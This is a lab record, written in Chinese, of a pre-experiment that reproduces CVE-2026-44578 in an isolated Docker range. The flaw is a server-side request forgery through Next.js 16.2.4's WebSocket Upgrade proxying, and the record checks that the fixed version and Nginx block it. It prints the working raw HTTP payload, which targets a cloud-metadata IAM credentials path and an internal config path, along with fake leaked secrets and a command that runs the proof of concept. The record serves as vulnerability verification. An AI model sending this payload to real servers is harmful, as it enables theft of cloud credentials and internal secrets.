# D0 安全预实验记录 — CVE-2026-44578

日期：2026-12-16
环境：Docker 29.9.3 / Docker Compose 5.7.0，Linux x86_64

## 1. 目标与结论

- 目标：验证 EchoLab 的 `vuln` 镜像（`next@16.2.4`）在隔离 Docker 靶场中可复现 CVE-2026-44578，默认修复镜像（`next@16.5.2`）不可复现，并确定稳定的 payload 变体。
- 结论：**验证通过**。
  - 漏洞镜像内 `next` 版本：`16.2.4`
  - 修复镜像内 `next` 版本：`16.5.2`
  - 漏洞版：原始 socket 发送 `GET http://127.0.0.1:80/<path> HTTP/1.1` + `Host: 127.0.0.1:13000` + `Connection: Upgrade` + `Upgrade: websocket` + WebSocket 握手头，Next.js 将 Upgrade 代理到同网络命名空间的假内部服务 `127.0.0.1:80`，响应泄露 `LAB-FAKE-*` 假凭证/假配置。
  - 修复版：同样请求返回空响应（连接被关闭），无数据泄露。
  - Nginx 入口：返回 `400 Bad Request`（拒绝绝对 URI 与 Upgrade 头），不会到达后端。

## 2. 镜像构建中的两个关键坑（已修复）

1. **pnpm 12 默认阻止依赖构建脚本**：`sharp` 安装脚本被拦截导致漏洞镜像 `pnpm add next@16.2.4` 失败。已在 `pnpm-workspace.yaml` 加入 `allowBuilds: { esbuild: true, sharp: true }`。
2. **漏洞镜像依赖被固定版覆盖**：`Dockerfile.vuln` 中先 `COPY . .` 再覆盖 `package.json` / `pnpm-lock.yaml` / `node_modules`（来自 deps 阶段），并在构建前断言 `next === 16.2.4`，否则 `pnpm build` 会因为源码中 16.5.2 的 lockfile 自动安装回修复版。

## 3. payload 变体实测

- 参考仓库 dinosn/CVE-2026-44578 的 `GET http:///path`（三斜杠）变体在本环境（Next.js 16.2.4 + Node 26.15）中会被解析为主机名 `latest`，`web-vuln` 日志显示：

  ```text
  Failed to proxy http://latest/meta-data/iam/security-credentials/echolab-role Error: getaddrinfo ENOTFOUND latest
  ```

- 参考 dwisiswant0/next-16.2.4-pocs 的绝对 URL 变体 `GET http://<host>:<port>/<path>` 实测成功：

  ```http
  GET http://127.0.0.1:80/latest/meta-data/iam/security-credentials/echolab-role HTTP/1.1
  Host: 127.0.0.1:13000
  Connection: Upgrade
  Upgrade: websocket
  Sec-WebSocket-Version: 13
  Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==
  ```

  漏洞版响应（节选）：

  ```json
  {"Code": "Success", "Type": "AWS-HMAC", "AccessKeyId": "LAB-FAKE-ACCESS-KEY-ECHOLAB-0001", "SecretAccessKey": "LAB-FAKE-SECRET-KEY-ECHOLAB-DO-NOT-USE", "Token": "LAB-FAKE-SESSION-TOKEN-ECHOLAB", "Expiration": "2099-12-31T23:59:59Z"}
  ```

  `/internal/config` 路径泄露：

  ```json
  {"service": "echolab-internal-admin", "db_password": "LAB-FAKE-DB-PASSWORD", "api_key": "LAB-FAKE-API-KEY", "jwt_secret": "LAB-FAKE-JWT-SECRET"}
  ```

- 假内部服务 `internal-secret-vuln` 访问日志显示来源为 `127.0.0.1`（Next.js 进程），证明请求在服务端发出。

## 4. 复现命令

```bash
make up                 # 生产栈（Nginx + 修复版 web + db/redis）
make vuln-up            # 隔离靶场：vuln:13000 / fixed:13001
make verify-all         # vuln PASS / fixed PASS / nginx PASS

# 或在 attacker 容器中验证（不经过宿主机端口）
docker compose -f docker-compose.vuln.yml --profile vuln exec attacker \
  python3 /lab/poc.py --target web-vuln:3000 --path /internal/config
```

## 5. 证据文件

- `docs/security/evidence/verify-all.log`：三场景验证输出
- `docs/security/evidence/sidecar-vuln.log`：假内部服务访问日志（来源 127.0.0.1）
- `security-lab/evidence/`：`verify.sh` 每次运行的时间戳日志（本地生成，不入库）
